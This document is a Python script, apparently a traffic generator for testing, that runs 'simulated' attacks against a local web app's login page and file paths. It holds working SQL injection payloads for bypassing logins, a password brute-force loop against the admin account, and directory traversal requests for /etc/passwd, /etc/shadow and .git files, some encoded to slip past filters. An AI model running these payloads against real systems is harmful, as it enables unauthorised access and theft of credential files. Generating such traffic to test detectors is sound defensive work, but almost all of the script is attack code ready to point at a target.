import urllib.request
import urllib.parse
import urllib.error
import time
import random
import logging
from typing import Any

# Configuration
BASE_URL = "http://localhost:6500"
LOGIN_URL = f"{BASE_URL}/login"
NUM_REQUESTS = 20

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

def make_request(url: str, params: dict[str, str] | None = None) -> tuple[int | None, str | None]:
    try:
        if params:
            query_string = urllib.parse.urlencode(params)
            full_url = f"{url}?{query_string}"
        else:
            full_url = url
            
        with urllib.request.urlopen(full_url) as response:
            return response.status, response.read().decode('utf-8')
    except urllib.error.HTTPError as e:
        return e.code, e.reason
    except Exception as e:
        logger.error(f"Request failed: {e}")
        return None, None

def run_sql_injection() -> None:
    logger.info("--- Starting SQL Injection Simulation ---")
    payloads = [
        "' OR '1'='1",
        "admin' --",
        "' UNION SELECT 1, 'admin', 'password' --",
        "admin' #",
        "' OR 1=1 --"
    ]
    
    for _ in range(5):
        username = random.choice(payloads)
        password = "password"
        logger.info(f"Trying SQL Injection with user: {username}")
        
        status, _ = make_request(LOGIN_URL, {'username': username, 'password': password})
        
        if status == 200:
            logger.info(f"Success! Logged in with payload: {username}")
        else:
            logger.info(f"Failed to login with payload: {username}")
        time.sleep(1)

def run_brute_force() -> None:
    logger.info("--- Starting Brute Force Simulation ---")
    target_user = "admin"
    passwords = ["123456", "password", "admin123", "qwerty", "letmein"]
    
    for pwd in passwords:
        logger.info(f"Brute forcing user '{target_user}' with password: {pwd}")
        
        status, _ = make_request(LOGIN_URL, {'username': target_user, 'password': pwd})
        
        if status == 200:
            logger.info(f"Success! Password found: {pwd}")
            break
        else:
            logger.info("Login failed.")
        time.sleep(0.5)

def run_directory_traversal() -> None:
    logger.info("--- Starting Directory Traversal Simulation ---")
    payloads = [
        "../../etc/passwd",
        "....//....//windows.ini",
        "/../../../../etc/shadow",
        "/.git/config",
        "/.git/logs/refs/heads/main",
        "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fshadow",
        "/etc/passwd%2525"
    ]
    
    for payload in payloads:
        url = f"{BASE_URL}/{payload}"
        logger.info(f"Requesting traversal URL: {url}")
        make_request(url)
        time.sleep(1)

if __name__ == "__main__":
    logger.info("Waiting for app to be ready...")
    time.sleep(2)
    
    run_sql_injection()
    time.sleep(2)
    run_brute_force()
    time.sleep(2)
    run_directory_traversal()
    
    logger.info("--- Simulation Complete ---")
